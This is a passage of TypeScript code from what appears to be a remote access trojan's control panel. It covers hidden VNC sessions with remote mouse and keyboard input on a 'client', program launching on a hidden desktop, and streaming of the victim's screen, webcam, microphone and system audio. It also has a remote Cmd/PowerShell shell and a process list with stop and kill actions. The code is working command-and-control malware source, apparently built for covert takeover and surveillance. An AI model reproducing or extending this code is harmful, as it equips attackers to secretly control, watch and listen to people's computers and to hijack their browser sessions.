    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/hvnc/stop`, { method: "POST" });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    if (!opts?.silent) toast("HVNC stop queued", "success");
    stopHvncViewers();
    if (hvncSession) {
      hvncSession = { ...hvncSession, active: false, message: "stopped" };
    }
    if (tabLive("hvnc")) patchHvncUi();
    else await loadHvncState(selectedId, false);
  } catch (err) {
    if (!opts?.silent) toast("HVNC stop failed", "error", (err as Error).message);
  }
}

async function requestHvncLaunch(targetPath: string): Promise<void> {
  if (!selectedId) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/hvnc/launch`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ targetPath }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Launch queued", "success");
  } catch (err) {
    toast("Launch failed", "error", (err as Error).message);
  }
}

function stopHvncViewers(): void {
  hvncRdkActive = false;
  if (rdkViewer) {
    try {
      rdkViewer.disconnect();
    } catch {
      /* ignore */
    }
    rdkViewer = null;
  }
  renderHvncWindows([]);
  if (hvncInputFlushTimer != null) {
    window.clearInterval(hvncInputFlushTimer);
    hvncInputFlushTimer = null;
  }
  if (hvncFramePollTimer != null) {
    window.clearInterval(hvncFramePollTimer);
    hvncFramePollTimer = null;
  }
  if (hvncMediaWs) {
    try {
      hvncMediaWs.onclose = null;
      hvncMediaWs.close();
    } catch {
      /* ignore */
    }
    hvncMediaWs = null;
  }
}

interface RdkPanelConfig {
  ok: boolean;
  enabled: boolean;
  relayUrl: string;
  clientId: string;
  token?: string;
}

async function startRdkHvncViewer(): Promise<boolean> {
  if (!tabLive("hvnc") || !selectedId || !hvncSession?.active) return false;
  if (rdkViewer) return hvncRdkActive;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/rdk`, { cache: "no-store" });
    if (!res.ok) return false;
    const cfg = (await res.json()) as RdkPanelConfig;
    if (!cfg.enabled || !cfg.relayUrl) return false;
    const canvas = document.getElementById("hvnc-canvas") as HTMLCanvasElement | null;
    if (!canvas) return false;
    const ph = document.getElementById("hvnc-ph");
    const mod = (await import(
      /* webpackIgnore: true */ "/vendor/rdk/remote-viewer.js?v=20261210-3"
    )) as {
      RemoteViewer: new (opts: Record<string, unknown>) => RdkViewerHandle;
    };
    if (typeof mod.RemoteViewer?.prototype?.closeWindow !== "function") {
      toast("Старый viewer.js в кэше браузера — обновите страницу (Ctrl+F5)", "error");
      return false;
    }
    hvncControlAbort?.abort();
    hvncControlAbort = null;

    let agentOnline = false;
    let viewer: RdkViewerHandle | null = null;

    const attached = await new Promise<boolean>((resolve) => {
      let settled = false;
      const done = (ok: boolean) => {
        if (settled) return;
        settled = true;
        resolve(ok);
      };
      viewer = new mod.RemoteViewer({
        url: cfg.relayUrl,
        clientId: cfg.clientId,
        token: cfg.token,
        canvas,
        mouse: true,
        keyboard: true,
        moveThrottleMs: 8,
        reconnectDelayMs: 1500,
        onAgentStatus: (online: boolean) => {
          agentOnline = online;
          if (!ph) return;
          if (online) {
            ph.hidden = true;
            done(true);
          } else {
            ph.hidden = false;
            ph.textContent = "Waiting for RDK agent…";
          }
        },
        onMeta: (meta: { width?: number; height?: number; type?: string; windows?: HvncWindowEntry[] }) => {
          if (meta?.type === "windows" && Array.isArray(meta.windows)) {
            renderHvncWindows(meta.windows);
            return;
          }
          if (meta?.width && meta?.height && hvncSession) {
            hvncSession = { ...hvncSession, frameWidth: meta.width, frameHeight: meta.height };
            patchHvncUi();
          }
        },
      });
      viewer.connect();
      viewer.listWindows?.();
      canvas.hidden = false;
      window.setTimeout(() => {
        if (!agentOnline) {
          try {
            viewer?.disconnect();
          } catch {
            /* ignore */
          }
          if (ph) {
            ph.hidden = false;
            ph.textContent = "RDK agent offline — using panel stream…";
          }
          done(false);
        }
      }, 12000);
    });

    if (attached && viewer) {
      rdkViewer = viewer;
      hvncRdkActive = true;
      return true;
    }
    rdkViewer = null;
    hvncRdkActive = false;
    return false;
  } catch {
    rdkViewer = null;
    hvncRdkActive = false;
    return false;
  }
}

async function startHvncViewers(): Promise<void> {
  if (!tabLive("hvnc") || !selectedId || !hvncSession?.active) return;
  const rdk = await startRdkHvncViewer();
  if (rdk) return;
  hvncRdkActive = false;
  startHvncMediaWs();
  if (hvncInputFlushTimer == null) {
    hvncInputFlushTimer = window.setInterval(() => void flushHvncInput(), 16);
  }
  if (hvncFramePollTimer == null) {
    hvncFramePollTimer = window.setInterval(() => void pullHvncFrame(), 500);
  }
  bindHvncControl();
}

function startHvncMediaWs(): void {
  if (!tabLive("hvnc") || !selectedId || !hvncSession?.active) return;
  if (hvncMediaWs && (hvncMediaWs.readyState === WebSocket.OPEN || hvncMediaWs.readyState === WebSocket.CONNECTING)) {
    return;
  }
  const proto = location.protocol === "https:" ? "wss:" : "ws:";
  const url = `${proto}//${location.host}${API}/clients/${encodeURIComponent(selectedId)}/hvnc/ws`;
  const ws = new WebSocket(url);
  ws.binaryType = "arraybuffer";
  hvncMediaWs = ws;

  ws.onopen = () => {
    hvncMediaWsBackoffMs = 1200;
  };

  ws.onmessage = (ev) => {
    if (!(ev.data instanceof ArrayBuffer)) return;
    const buf = new Uint8Array(ev.data);
    if (buf.length > 5 && buf[0] === 1) {
      hvncLastFrameAt = Date.now();
      void drawHvncJpeg(buf.subarray(5));
    }
  };

  ws.onclose = () => {
    if (hvncMediaWs === ws) hvncMediaWs = null;
    if (tabLive("hvnc") && hvncSession?.active) {
      const delay = hvncMediaWsBackoffMs;
      hvncMediaWsBackoffMs = Math.min(8000, Math.round(hvncMediaWsBackoffMs * 1.4));
      window.setTimeout(() => startHvncMediaWs(), delay);
    }
  };
}

async function pullHvncFrame(): Promise<void> {
  if (!selectedId || !tabLive("hvnc") || hvncPullingFrame || !hvncSession?.active) return;
  // Prefer WS; HTTP is fallback when WS is quiet
  if (hvncMediaWs?.readyState === WebSocket.OPEN && Date.now() - hvncLastFrameAt < 2000) return;
  hvncPullingFrame = true;
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/hvnc/frame?t=${Date.now()}`,
      { cache: "no-store" }
    );
    if (!res.ok || res.status === 204) return;
    const at = Number(res.headers.get("X-Frame-At") || 0);
    if (at && at <= hvncLastFrameAt) return;
    hvncLastFrameAt = at || Date.now();
    const blob = await res.blob();
    const bmp = await createImageBitmap(blob);
    const canvas = document.getElementById("hvnc-canvas") as HTMLCanvasElement | null;
    const ph = document.getElementById("hvnc-ph");
    if (canvas && canvas.isConnected) {
      if (canvas.width !== bmp.width || canvas.height !== bmp.height) {
        canvas.width = bmp.width;
        canvas.height = bmp.height;
      }
      const ctx = canvas.getContext("2d");
      ctx?.drawImage(bmp, 0, 0);
      canvas.hidden = false;
    }
    bmp.close();
    if (ph) ph.hidden = true;
  } catch {
    /* ignore */
  } finally {
    hvncPullingFrame = false;
  }
}

async function drawHvncJpeg(jpeg: Uint8Array): Promise<void> {
  if (hvncDrawing) return;
  hvncDrawing = true;
  try {
    const blob = new Blob([jpeg.buffer.slice(jpeg.byteOffset, jpeg.byteOffset + jpeg.byteLength) as ArrayBuffer], {
      type: "image/jpeg",
    });
    const bmp = await createImageBitmap(blob);
    const canvas = document.getElementById("hvnc-canvas") as HTMLCanvasElement | null;
    const ph = document.getElementById("hvnc-ph");
    if (canvas && canvas.isConnected) {
      if (canvas.width !== bmp.width || canvas.height !== bmp.height) {
        canvas.width = bmp.width;
        canvas.height = bmp.height;
      }
      const ctx = canvas.getContext("2d");
      ctx?.drawImage(bmp, 0, 0);
      canvas.hidden = false;
    }
    bmp.close();
    if (ph) ph.hidden = true;
  } catch {
    /* ignore */
  } finally {
    hvncDrawing = false;
  }
}

function toggleHvncFullscreen(): void {
  const stage = document.getElementById("hvnc-stage");
  if (!stage) return;
  if (document.fullscreenElement === stage) {
    void document.exitFullscreen?.().finally(() => syncStageFullscreenClass());
  } else if (!document.fullscreenElement) {
    void stage.requestFullscreen?.().finally(() => syncStageFullscreenClass());
  } else {
    void document.exitFullscreen?.().then(() => stage.requestFullscreen?.()).finally(() => syncStageFullscreenClass());
  }
}

const HVNC_INPUT_CRITICAL = new Set([
  "mousedown",
  "mouseup",
  "dblclick",
  "wheel",
  "keydown",
  "keyup",
  "click",
  "type",
]);

function trimHvncInputBuf(): void {
  const max = 160;
  while (hvncInputBuf.length > max) {
    const mi = hvncInputBuf.findIndex((e) => e.type === "mousemove");
    if (mi >= 0) hvncInputBuf.splice(mi, 1);
    else {
      const ni = hvncInputBuf.findIndex(
        (e) => typeof e.type === "string" && !HVNC_INPUT_CRITICAL.has(e.type)
      );
      if (ni >= 0) hvncInputBuf.splice(ni, 1);
      else hvncInputBuf.shift();
    }
  }
}

function queueHvncInput(ev: Record<string, unknown>, urgent = false): void {
  if (!hvncSession?.active) return;
  hvncInputBuf.push(ev);
  trimHvncInputBuf();
  if (urgent) void flushHvncInput();
}

async function flushHvncInput(): Promise<void> {
  if (!selectedId || !hvncInputBuf.length || !hvncSession?.active || hvncInputFlushing) return;
  hvncInputFlushing = true;
  try {
    while (hvncInputBuf.length && hvncSession?.active) {
      const batch = hvncInputBuf.splice(0, 48);
      const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/hvnc/input`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ events: batch }),
      });
      if (!res.ok) {
        hvncInputBuf.unshift(...batch);
        trimHvncInputBuf();
        break;
      }
    }
  } catch {
    /* keep remaining buf for next tick */
  } finally {
    hvncInputFlushing = false;
  }
}

function bindHvncControl(): void {
  if (hvncRdkActive) return;
  const canvas = document.getElementById("hvnc-canvas") as HTMLCanvasElement | null;
  const stage = document.getElementById("hvnc-stage");
  const target = canvas as HTMLElement | null;
  if (!target || !stage || !hvncSession?.active) return;

  hvncControlAbort?.abort();
  const ac = new AbortController();
  hvncControlAbort = ac;
  const { signal } = ac;

  stage.addEventListener("mousedown", () => stage.focus(), { signal });
  const normFromEvent = (ev: MouseEvent) =>
    normCanvasCoords(ev, target as HTMLCanvasElement);

  const onMove = (ev: MouseEvent) => {
    const { x, y } = normFromEvent(ev);
    queueHvncInput({ type: "mousemove", x, y, button: ev.button + 1 });
  };
  const onDown = (ev: MouseEvent) => {
    ev.preventDefault();
    stage.focus();
    const { x, y } = normFromEvent(ev);
    queueHvncInput({ type: "mousedown", x, y, button: ev.button + 1 }, true);
  };
  const onUp = (ev: MouseEvent) => {
    const { x, y } = normFromEvent(ev);
    queueHvncInput({ type: "mouseup", x, y, button: ev.button + 1 }, true);
  };
  const onDbl = (ev: MouseEvent) => {
    const { x, y } = normFromEvent(ev);
    queueHvncInput({ type: "dblclick", x, y, button: 1 }, true);
  };
  target.addEventListener("mousemove", onMove, { signal });
  target.addEventListener("mousedown", onDown, { signal });
  target.addEventListener("dblclick", onDbl, { signal });
  window.addEventListener("mouseup", onUp, { signal });
  target.addEventListener("contextmenu", (ev) => ev.preventDefault(), { signal });
  target.addEventListener("wheel", (ev) => {
    ev.preventDefault();
    const { x, y } = normFromEvent(ev);
    queueHvncInput({ type: "wheel", x, y, wheel: ev.deltaY > 0 ? 1 : -1 }, true);
  }, { passive: false, signal });
  const hvncMods = (ev: KeyboardEvent) => ev.ctrlKey || ev.altKey || ev.metaKey;
  const onKey = (type: "keydown" | "keyup") => (ev: KeyboardEvent) => {
    if (ev.repeat && type === "keydown") return;
    ev.preventDefault();
    const mod = hvncMods(ev);
    const printable = ev.key.length === 1 && !mod;
    if (type === "keyup" && printable) return;
    if (type === "keydown" && printable) {
      queueHvncInput({ type: "type", text: ev.key, x: 0, y: 0 }, true);
      return;
    }
    queueHvncInput(ssKeyEvent(type, ev), true);
  };
  stage.addEventListener("keydown", onKey("keydown"), { signal });
  stage.addEventListener("keyup", onKey("keyup"), { signal });
}

async function pullSsFrame(): Promise<void> {
  if (!selectedId || !tabLive("screen") || ssPullingFrame) return;
  // Never race a healthy WS stream
  if (ssViewerWsLive() && Date.now() - ssLastFrameAt < 2000) return;
  ssPullingFrame = true;
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/ss/frame?t=${Date.now()}`,
      { cache: "no-store" }
    );
    if (!res.ok) return;
    const at = Number(res.headers.get("X-Frame-At") || 0);
    if (at && at <= ssLastFrameAt) return;
    const buf = new Uint8Array(await res.arrayBuffer());
    if (buf.length < 200) return;
    ssLastFrameAt = at || Date.now();
    // Same coalescer as WS — no direct canvas paint races
    presentSsJpeg(buf);
  } catch {
    /* ignore */
  } finally {
    ssPullingFrame = false;
  }
}

async function pullSsCam(): Promise<void> {
  if (!selectedId || !tabLive("screen") || ssPullingCam) return;
  if (!ssWantWebcam && !ssSession?.webcam) return;
  if (ssViewerWsLive() && Date.now() - ssLastCamAt < 2000) return;
  ssPullingCam = true;
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/ss/cam?t=${Date.now()}`,
      { cache: "no-store" }
    );
    if (!res.ok) return;
    const at = Number(res.headers.get("X-Frame-At") || 0);
    if (at && at <= ssLastCamAt) return;
    const buf = new Uint8Array(await res.arrayBuffer());
    if (buf.length < 200) return;
    ssLastCamAt = at || Date.now();
    presentSsCamJpeg(buf);
  } catch {
    /* ignore */
  } finally {
    ssPullingCam = false;
  }
}

async function pullSsAudio(source: "mic" | "system"): Promise<void> {
  if (!selectedId || !tabLive("screen")) return;
  const since = source === "mic" ? ssMicSince : ssSysSince;
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/ss/audio?source=${source}&since=${since}`,
      { cache: "no-store" }
    );
    if (res.status === 204 || !res.ok) return;
    const at = Number(res.headers.get("X-Audio-At") || 0);
    const rate = Number(res.headers.get("X-Sample-Rate") || 16000) || 16000;
    const ch = Number(res.headers.get("X-Channels") || 1) || 1;
    if (source === "mic") ssMicSince = at;
    else ssSysSince = at;
    const buf = await res.arrayBuffer();
    playPcm(buf, rate, ch);
  } catch {
    /* ignore */
  }
}

function playPcm(arrayBuffer: ArrayBuffer, sampleRate: number, channels: number): void {
  try {
    const rate = sampleRate || 48000;
    const ch = Math.max(1, channels || 1);
    if (!ssAudioCtx || ssAudioCtx.state === "closed") {
      ssAudioCtx = new AudioContext({ sampleRate: rate });
      ssNextTime = 0;
    }
    if (ssAudioCtx.state === "suspended") void ssAudioCtx.resume();
    const ctx = ssAudioCtx;
    const samples = new Int16Array(arrayBuffer);
    if (!samples.length) return;
    const frames = Math.floor(samples.length / ch);
    if (frames <= 0) return;
    // Decode at the source rate; browser resamples to ctx.sampleRate if needed
    const audioBuf = ctx.createBuffer(ch, frames, rate);
    for (let c = 0; c < ch; c++) {
      const data = audioBuf.getChannelData(c);
      for (let i = 0; i < frames; i++) {
        data[i] = (samples[i * ch + c] ?? 0) / 32768;
      }
    }
    const src = ctx.createBufferSource();
    src.buffer = audioBuf;
    const gain = ctx.createGain();
    gain.gain.value = 1;
    src.connect(gain);
    gain.connect(ctx.destination);
    const now = ctx.currentTime;
    // Tight playout queue — less lag, less gap
    if (ssNextTime < now + 0.04) ssNextTime = now + 0.015;
    // Drop backlog if we're more than 350ms ahead (avoid growing delay)
    if (ssNextTime > now + 0.35) ssNextTime = now + 0.04;
    src.start(ssNextTime);
    ssNextTime += audioBuf.duration;
  } catch {
    /* ignore autoplay / decode */
  }
}

function renderTerminal(): void {
  const panel = $("terminal-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }
  const outHtml = termLines.length
    ? termLines.join("")
    : `<span class="muted">Remote shell ready. Choose Cmd or PowerShell and run a command.</span>`;
  panel.innerHTML = `<div class="tc-term">
    <div class="tc-term__toolbar">
      <label class="muted" for="term-shell">Shell</label>
      <select id="term-shell" class="tc-term__shell">
        <option value="cmd" ${termShell === "cmd" ? "selected" : ""}>Cmd</option>
        <option value="powershell" ${termShell === "powershell" ? "selected" : ""}>PowerShell</option>
      </select>
      <button type="button" class="btn btn--ghost btn--sm" id="term-clear">Clear</button>
      <span class="muted" style="margin-left:auto;font-size:.7rem">${termBusy ? "running…" : "ready"}</span>
    </div>
    <div class="tc-term__out" id="term-out">${outHtml}</div>
    <form class="tc-term__form" id="term-form">
      <input class="tc-term__input" id="term-input" type="text" autocomplete="off"
        placeholder="${termShell === "powershell" ? "Get-Process | Select -First 5" : "whoami & hostname"}" ${termBusy ? "disabled" : ""} />
      <button class="btn btn--run" type="submit" ${termBusy ? "disabled" : ""}>Run</button>
    </form>
  </div>`;

  $("term-shell")?.addEventListener("change", (ev) => {
    const v = (ev.target as HTMLSelectElement).value;
    termShell = v === "powershell" ? "powershell" : "cmd";
  });
  $("term-clear")?.addEventListener("click", () => {
    termLines = [];
    renderTerminal();
  });
  $("term-form")?.addEventListener("submit", (ev) => {
    ev.preventDefault();
    void runTerminalCommand();
  });
  const out = document.getElementById("term-out");
  if (out) out.scrollTop = out.scrollHeight;
}

async function runTerminalCommand(): Promise<void> {
  if (!selectedId || termBusy) return;
  const input = document.getElementById("term-input") as HTMLInputElement | null;
  const cmd = (input?.value || "").trim();
  if (!cmd) return;
  termBusy = true;
  termLines.push(`<div class="term-in">$ ${esc(cmd)}</div>`);
  if (input) input.value = "";
  renderTerminal();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ type: "terminal_exec", targetPath: cmd, shell: termShell }),
    });
    const data = (await res.json()) as { ok: boolean; command?: { id: string }; error?: string };
    if (!data.ok || !data.command?.id) throw new Error(data.error || `Server ${res.status}`);
    termPendingId = data.command.id;
    toast("Command queued", "info");
    void pollTerminalResults();
  } catch (err) {
    termBusy = false;
    termPendingId = null;
    termLines.push(`<div class="term-err">${esc((err as Error).message)}</div>`);
    renderTerminal();
  }
}

async function pollTerminalResults(): Promise<void> {
  if (!selectedId || !tabLive("terminal")) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`);
    if (!res.ok) return;
    const data = (await res.json()) as { commands: TcCommand[] };
    const terms = (data.commands ?? []).filter((c) => c.type === "terminal_exec");
    if (termPendingId) {
      const hit = terms.find((c) => c.id === termPendingId);
      if (hit && (hit.status === "done" || hit.status === "failed")) {
        const cls = hit.status === "done" ? "term-ok" : "term-err";
        termLines.push(`<div class="${cls}">${esc(hit.result || "(empty)")}</div>`);
        termPendingId = null;
        termBusy = false;
        if (tabLive("terminal")) renderTerminal();
      }
    }
  } catch {
    /* ignore */
  }
}

interface ProcNode extends ProcEntry {
  depth: number;
  hasChildren: boolean;
}

function buildProcRows(procs: ProcEntry[], tree: boolean, q: string): ProcNode[] {
  const query = q.trim().toLowerCase();
  const byParent = new Map<number, ProcEntry[]>();
  const byPid = new Map(procs.map((p) => [p.pid, p]));
  const pids = new Set(procs.map((p) => p.pid));

  for (const p of procs) {
    const parent = p.ppid > 0 && pids.has(p.ppid) && p.ppid !== p.pid ? p.ppid : 0;
    const list = byParent.get(parent) ?? [];
    list.push(p);
    byParent.set(parent, list);
  }
  for (const list of byParent.values()) {
    list.sort((a, b) => a.name.localeCompare(b.name) || a.pid - b.pid);
  }

  const matches = (p: ProcEntry) => {
    if (!query) return true;
    return (
      p.name.toLowerCase().includes(query) ||
      String(p.pid).includes(query) ||
      (p.path || "").toLowerCase().includes(query)
    );
  };

  if (!tree) {
    return procs
      .filter(matches)
      .sort((a, b) => a.name.localeCompare(b.name) || a.pid - b.pid)
      .map((p) => ({ ...p, depth: 0, hasChildren: false }));
  }

  const keep = new Set<number>();
  if (query) {
    for (const p of procs) {
      if (!matches(p)) continue;
      let cur: ProcEntry | undefined = p;
      const guard = new Set<number>();
      while (cur && !guard.has(cur.pid)) {
        guard.add(cur.pid);
        keep.add(cur.pid);
        cur = cur.ppid > 0 ? byPid.get(cur.ppid) : undefined;
      }
    }
  }

  const out: ProcNode[] = [];
  const walk = (parentPid: number, depth: number) => {
    const kids = byParent.get(parentPid) ?? [];
    for (const p of kids) {
      if (query && !keep.has(p.pid)) continue;
      const children = byParent.get(p.pid) ?? [];
      const visibleChildren = query ? children.filter((c) => keep.has(c.pid)) : children;
      out.push({ ...p, depth, hasChildren: visibleChildren.length > 0 });
      // Expand while searching, or when user toggled open
      const open = query.length > 0 || procExpanded.has(p.pid);
      if (open && visibleChildren.length) walk(p.pid, depth + 1);
    }
  };
  walk(0, 0);
  return out;
}

function renderTasks(): void {
  const panel = $("tasks-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }
  const procs = procSnapshot?.processes ?? [];
  const rows = buildProcRows(procs, procTreeMode, procSearch);
  const when = procSnapshot?.updatedAt ? timeAgo(procSnapshot.updatedAt) : "—";
  const err = procSnapshot?.error ? `<div class="empty">${esc(procSnapshot.error)}</div>` : "";

  panel.innerHTML = `<div class="tc-tasks">
    <div class="tc-tasks__bar">
      <input class="tc-tasks__search" id="proc-search" type="search" placeholder="Search name / PID / path"
        value="${esc(procSearch)}" />
      <div class="tc-tasks__view">
        <button type="button" class="btn btn--ghost btn--sm ${procTreeMode ? "" : "btn--run"}" id="proc-flat">List</button>
        <button type="button" class="btn btn--ghost btn--sm ${procTreeMode ? "btn--run" : ""}" id="proc-tree">Tree</button>
      </div>
      <button type="button" class="btn btn--ghost btn--sm" id="proc-refresh" ${procLoading ? "disabled" : ""}>${procLoading ? "Loading…" : "Refresh"}</button>
      <span class="tc-tasks__meta">${procs.length} procs · ${when}</span>
    </div>
    ${err}
    <div class="tc-tasks__table-wrap">
      ${
        !procSnapshot
          ? `<div class="empty">${procLoading ? "Loading processes…" : "Click Refresh to load processes."}</div>`
          : rows.length === 0
            ? `<div class="empty">No processes match.</div>`
            : `<div class="tc-tasks__grid" role="table">
        <div class="tc-tasks__head" role="row">
          <div role="columnheader">Name</div>
          <div role="columnheader">PID</div>
          <div role="columnheader">PPID</div>
          <div role="columnheader">Mem</div>
          <div role="columnheader"></div>
        </div>
        ${rows
          .map((p) => {
            const padLeft = procTreeMode ? Math.min(p.depth, 12) * 14 : 0;
            const open = procSearch.trim().length > 0 || procExpanded.has(p.pid);
            const twist =
              procTreeMode && p.hasChildren
                ? `<button type="button" class="tc-tasks__twist proc-twist" data-pid="${p.pid}" aria-label="toggle">${open ? "▾" : "▸"}</button>`
                : `<span class="tc-tasks__twist-spacer"></span>`;
            const mem = p.memoryMb ? `${p.memoryMb} MB` : "—";
            return `<div class="tc-tasks__row" role="row" data-pid="${p.pid}">
              <div class="tc-tasks__cell-name" role="cell">
                <div class="tc-tasks__name" style="padding-left:${padLeft}px" title="${esc(p.path || p.name)}">
                  ${twist}<span>${esc(p.name)}</span>
                </div>
                ${p.path ? `<div class="tc-tasks__path" style="padding-left:${padLeft + 28}px" title="${esc(p.path)}">${esc(p.path)}</div>` : ""}
              </div>
              <div class="tc-tasks__pid" role="cell">${p.pid}</div>
              <div class="tc-tasks__pid" role="cell">${p.ppid || "—"}</div>
              <div class="tc-tasks__mem" role="cell">${esc(mem)}</div>
              <div class="tc-tasks__actions" role="cell">
                <button type="button" class="btn btn--ghost btn--sm proc-stop" data-pid="${p.pid}" data-name="${esc(p.name)}">Stop</button>
                <button type="button" class="btn btn--ghost btn--sm proc-kill" data-pid="${p.pid}" data-name="${esc(p.name)}">Kill</button>
              </div>
            </div>`;
          })
          .join("")}
      </div>`
      }
    </div>
  </div>`;

  $("proc-search")?.addEventListener("input", (ev) => {
    procSearch = (ev.target as HTMLInputElement).value;
    renderTasks();
    ($("proc-search") as HTMLInputElement | null)?.focus();
    const el = $("proc-search") as HTMLInputElement;
    const len = el.value.length;
    el.setSelectionRange(len, len);
  });
  $("proc-flat")?.addEventListener("click", () => {
    procTreeMode = false;
    renderTasks();
  });
  $("proc-tree")?.addEventListener("click", () => {
    procTreeMode = true;
    renderTasks();
  });
  $("proc-refresh")?.addEventListener("click", () => void refreshProcesses());
  panel.querySelectorAll<HTMLElement>(".proc-twist").forEach((btn) => {
    btn.addEventListener("click", () => {
      const pid = Number(btn.dataset.pid);
      if (procExpanded.has(pid)) procExpanded.delete(pid);
      else procExpanded.add(pid);
      renderTasks();
    });
  });
  panel.querySelectorAll<HTMLElement>(".proc-stop").forEach((btn) => {
    btn.addEventListener("click", () => void killProcess(Number(btn.dataset.pid), btn.dataset.name || "", false));
  });
  panel.querySelectorAll<HTMLElement>(".proc-kill").forEach((btn) => {
    btn.addEventListener("click", () => void killProcess(Number(btn.dataset.pid), btn.dataset.name || "", true));
  });
}

async function loadProcesses(clientId: string, autoRefresh: boolean): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/processes`, {
      cache: "no-store",
    });
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) return;
    const data = (await res.json()) as { snapshot: ProcSnapshot | null };
    if (data.snapshot && data.snapshot.updatedAt > procLastUpdatedAt) {
      procSnapshot = data.snapshot;
      procLastUpdatedAt = data.snapshot.updatedAt;
      if (procExpanded.size === 0 && data.snapshot.processes?.length) {
        const pids = new Set(data.snapshot.processes.map((p) => p.pid));
        for (const p of data.snapshot.processes) {
          const parentOk = p.ppid > 0 && pids.has(p.ppid) && p.ppid !== p.pid;
          if (!parentOk) procExpanded.add(p.pid); // expand roots once
        }
      }
      if (tabLive("tasks")) renderTasks();
    }
    if (autoRefresh && (!data.snapshot || Date.now() - (data.snapshot.updatedAt || 0) > 15_000)) {
      void refreshProcesses();
    }
  } catch {
    /* ignore */
  }
}

async function refreshProcesses(): Promise<void> {
  if (!selectedId || procLoading) return;
  procLoading = true;
  if (tabLive("tasks")) renderTasks();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/processes/refresh`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    toast("Process list queued", "info");
    // poll snapshot a few times
    for (let i = 0; i < 8; i++) {
      await new Promise((r) => setTimeout(r, 700));
      const before = procLastUpdatedAt;
      await loadProcesses(selectedId, false);
      if (procLastUpdatedAt > before) break;
    }
  } catch (err) {
    toast("Refresh failed", "error", (err as Error).message);
  } finally {
    procLoading = false;
    if (tabLive("tasks")) renderTasks();
  }
}

async function killProcess(pid: number, name: string, force: boolean): Promise<void> {
  if (!selectedId || !pid) return;
  const ok = await confirmModal(
    force ? "Force kill process?" : "Stop process?",
    `${force ? "Kill" : "Stop"} <b>${esc(name)}</b> (PID ${pid})?`,
    force ? "Kill" : "Stop"
  );
  if (!ok) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/processes/kill`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ pid, force }),
    });
    const data = (await res.json()) as { ok: boolean; command?: { id: string }; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    procPendingKill = data.command?.id ?? null;
    toast(force ? "Kill queued" : "Stop queued", "success");
    void pollTaskCommands();
  } catch (err) {
    toast("Queue failed", "error", (err as Error).message);
  }
}

async function pollTaskCommands(): Promise<void> {
  if (!selectedId || activeTab !== "tasks") return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`);
    if (!res.ok) return;
    const data = (await res.json()) as { commands: TcCommand[] };
    if (procPendingKill) {
      const hit = (data.commands ?? []).find((c) => c.id === procPendingKill);
      if (hit && (hit.status === "done" || hit.status === "failed")) {
        toast(hit.result || hit.status, hit.status === "done" ? "success" : "error");
        procPendingKill = null;
        void refreshProcesses();
      }
    }
  } catch {
    /* ignore */
  }
}

let brandIconSeq = 0;

/** Official Chrome logo (google.com/chrome/static/images/chrome-logo.svg). */
function iconSvgChrome(): string {
  const id = `c${++brandIconSeq}`;
  return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" width="22" height="22" aria-hidden="true">
    <defs>
      <linearGradient id="tcChA${id}" x1="3.2173" y1="15" x2="44.7812" y2="15" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#d93025"/><stop offset="1" stop-color="#ea4335"/>
      </linearGradient>
      <linearGradient id="tcChB${id}" x1="20.7219" y1="47.6791" x2="41.5039" y2="11.6837" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#fcc934"/><stop offset="1" stop-color="#fbbc04"/>
      </linearGradient>
      <linearGradient id="tcChC${id}" x1="26.5981" y1="46.5015" x2="5.8161" y2="10.506" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#1e8e3e"/><stop offset="1" stop-color="#34a853"/>
      </linearGradient>
    </defs>
    <circle cx="24" cy="23.9947" r="12" fill="#fff"/>
    <path d="M24 12H44.7812a23.9939 23.9939 0 0 0-41.5639.0029L13.6079 30l.0093-.0024A11.9852 11.9852 0 0 1 24 12Z" fill="url(#tcChA${id})"/>
    <circle cx="24" cy="24" r="9.5" fill="#1a73e8"/>
    <path d="M34.3913 30.0029 24.0007 48A23.994 23.994 0 0 0 44.78 12.0031H23.9989l-.0025.0093A11.985 11.985 0 0 1 34.3913 30.0029Z" fill="url(#tcChB${id})"/>
    <path d="M13.6086 30.0031 3.218 12.006A23.994 23.994 0 0 0 24.0025 48L34.3931 30.0029l-.0067-.0068a11.9852 11.9852 0 0 1-20.7778.007Z" fill="url(#tcChC${id})"/>
  </svg>`;
}

/** Official Microsoft Edge 2019 logo. */
function iconSvgEdge(): string {
  const id = `e${++brandIconSeq}`;
